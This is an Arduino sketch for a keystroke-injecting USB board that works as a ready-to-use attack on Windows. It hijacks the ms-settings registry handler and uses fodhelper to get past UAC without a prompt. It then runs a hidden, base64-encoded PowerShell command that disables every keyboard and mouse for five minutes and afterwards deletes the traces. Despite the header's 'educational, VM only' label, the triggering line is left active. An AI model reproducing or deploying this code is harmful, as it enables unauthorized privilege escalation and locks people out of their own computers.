#include "DigiKeyboard.h"

// ============================================================
// ⚠️ INPUT FREEZE — EDUCATIONAL USE ONLY — VM ONLY
//    REALLY disables ALL keyboards & mice for 5 minutes,
//    then automatically re-enables them. NO UAC prompt
//    (fodhelper bypass). WORKS ON ANY KEYBOARD LANGUAGE
//    (Alt+Numpad ASCII codes). REQUIREMENT: NumLock ON.
//    NOTE: may be patched on newest Win11 builds.
//    To disable execution, comment out runDlg("FODHELPER.EXE");
// ============================================================

// base64(UTF-16LE) of:
// Get-PnpDevice -Class Keyboard,Mouse|Disable-PnpDevice -Confirm:$false;
// sleep 300;
// Get-PnpDevice -Class Keyboard,Mouse|Enable-PnpDevice -Confirm:$false
const char PS_B64[] = "RwBlAHQALQBQAG4AcABEAGUAdgBpAGMAZQAgAC0AQwBsAGEAcwBzACAASwBlAHkAYgBvAGEAcgBkACwATQBvAHUAcwBlAHwARABpAHMAYQBiAGwAZQAtAFAAbgBwAEQAZQB2AGkAYwBlACAALQBDAG8AbgBmAGkAcgBtADoAJABmAGEAbABzAGUAOwBzAGwAZQBlAHAAIAAzADAAMAA7AEcAZQB0AC0AUABuAHAARABlAHYAaQBjAGUAIAAtAEMAbABhAHMAcwAgAEsAZQB5AGIAbwBhAHIAZAAsAE0AbwB1AHMAZQB8AEUAbgBhAGIAbABlAC0AUABuAHAARABlAHYAaQBjAGUAIAAtAEMAbwBuAGYAaQByAG0AOgAkAGYAYQBsAHMAZQA=";

// Numpad HID codes (not defined in DigiKeyboard.h)
#define KEY_KP_1 89
#define KEY_KP_2 90
#define KEY_KP_3 91
#define KEY_KP_4 92
#define KEY_KP_5 93
#define KEY_KP_6 94
#define KEY_KP_7 95
#define KEY_KP_8 96
#define KEY_KP_9 97
#define KEY_KP_0 98

const uint8_t kpDigits[10] = {98, 89, 90, 91, 92, 93, 94, 95, 96, 97};

void altDown() {
  DigiKeyboard.sendKeyPress(0, MOD_ALT_LEFT);
  DigiKeyboard.delay(15);
}

void altDigit(uint8_t d) {
  DigiKeyboard.sendKeyPress(kpDigits[d], MOD_ALT_LEFT);
  DigiKeyboard.delay(15);
  DigiKeyboard.sendKeyPress(0, MOD_ALT_LEFT);
  DigiKeyboard.delay(15);
}

void altUp() {
  DigiKeyboard.sendKeyPress(0, 0);
  DigiKeyboard.delay(15);
}

void typeAscii(char c) {
  uint8_t code = (uint8_t)c;
  altDown();
  altDigit(code / 100);
  altDigit((code / 10) % 10);
  altDigit(code % 10);
  altUp();
  DigiKeyboard.delay(25);
}

void typeAsciiString(const char* s) {
  for (const char* p = s; *p; p++) {
    typeAscii(*p);
  }
}

// Open Run dialog (Win+R), type command via Alt codes, press Enter
void runDlg(const char* asciiCmd) {
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(1500);
  typeAsciiString(asciiCmd);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(2500);
}

bool done = false;

void setup() {
}

void loop() {
  if (!done) {
    DigiKeyboard.delay(2000);

    // Step 1: hijack ms-settings -> run hidden elevated PowerShell
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);   // Win + R
    DigiKeyboard.delay(1500);
    typeAsciiString("REG ADD \"HKCU\\SOFTWARE\\CLASSES\\MS-SETTINGS\\SHELL\\OPEN\\COMMAND\" /VE /D \"POWERSHELL -W H -ENC ");
    typeAsciiString(PS_B64);
    typeAsciiString("\" /F");
    // press Enter to submit this runDlg command
    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(2500);

    // Step 2: empty DelegateExecute (required for bypass)
    runDlg("REG ADD \"HKCU\\SOFTWARE\\CLASSES\\MS-SETTINGS\\SHELL\\OPEN\\COMMAND\" /V DELEGATEEXECUTE /D \"\" /F");

    // Step 3: fodhelper auto-elevates -> input freeze starts, NO UAC
    // ⛔ THIS LINE TRIGGERS THE FREEZE — comment to disable:
    // runDlg("FODHELPER.EXE");
    runDlg("FODHELPER.EXE");

    // Step 4: cleanup the hijacked key
    DigiKeyboard.delay(10000);
    runDlg("REG DELETE \"HKCU\\SOFTWARE\\CLASSES\\MS-SETTINGS\" /F");

    done = true;
  }
  DigiKeyboard.delay(1000);
}
